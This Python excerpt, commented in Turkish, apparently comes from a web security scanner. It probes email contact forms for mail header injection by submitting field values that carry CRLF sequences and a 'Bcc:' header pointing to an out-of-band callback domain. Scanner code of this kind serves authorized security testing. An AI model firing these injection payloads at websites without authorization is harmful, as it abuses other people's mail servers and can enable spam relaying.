    _FORM_SEQS = ("\r\n", "\n", "%0d%0a")
    _MAX_FORMS = 8

    @staticmethod
    def _mail_fields(inputs: List[Dict]) -> List[Dict]:
        """E-posta başlığına girebilecek alanlar: e-posta, ad, konu, mesaj."""
        out = []
        for inp in inputs or []:
            if not isinstance(inp, dict) or not inp.get("name"):
                continue
            if str(inp.get("type") or "text").lower() in _NON_TEXT_TYPES:
                continue
            if (classify_input_context(inp) in _MAIL_HEADER_CONTEXTS
                    or _MAIL_HEADER_NAME_RX.search(str(inp["name"]))):
                out.append(inp)
        return out

    def probe_forms(self, forms: List[Dict]) -> int:
        """E-posta alanı olan formların başlığa giden alanlarına ``Bcc:`` enjekte et.

        Sunucu alanı mail başlığına süzmeden koyarsa ``Bcc`` satırı ayrı başlık
        olur ve ileti OAST alanımızdaki adrese de gider → interactsh SMTP
        etkileşimi kaydeder (kesin kanıt, yansımaya gerek yok). Eskiden yalnız URL
        parametreleri ve gözlenemeyen ``@evil.invalid`` deneniyordu; iletişim
        formunun alanlarına hiç yük gitmiyordu. Gönderilen istek sayısını döner."""
        dom = get_active_oob_domain()
        if not dom:
            logger.info("[SMTP] OAST alanı yok — form başlık enjeksiyonu gözlenemez, atlandı")
            return 0
        sent = 0
        mail_forms = [f for f in forms or [] if isinstance(f, dict) and f.get("action")
                      and any(classify_input_context(i) == "email"
                              for i in f.get("inputs") or [] if isinstance(i, dict))]
        for form in mail_forms[:self._MAX_FORMS]:
            inputs = form.get("inputs") or []
            method = str(form.get("method") or "POST").upper()
            base = self.form_base_data(inputs)
            captured = form if form.get("source") == "spa_submit_capture" else None
            for inp in self._mail_fields(inputs):
                name = inp["name"]
                tag = re.sub(r"[^a-z0-9]", "", str(name).lower())[:20] or "f"
                rcpt = f"{MAIL_INJECTION_LOCALPART}-{tag}@{dom}"
                prefix = str(base.get(name) or "test")
                for seq in self._FORM_SEQS:
                    data = dict(base)
                    data[name] = f"{prefix}{seq}Bcc: {rcpt}"
                    sent += len(self.submit_form_variants(form["action"], data, method,
                                                          timeout=10, form=captured))
        if mail_forms:
            logger.info("[SMTP] %d e-posta formuna Bcc başlık enjeksiyonu: %d istek "
                        "(kanıt OAST SMTP etkileşimi olarak raporlanır)",
                        min(len(mail_forms), self._MAX_FORMS), sent)
        return sent
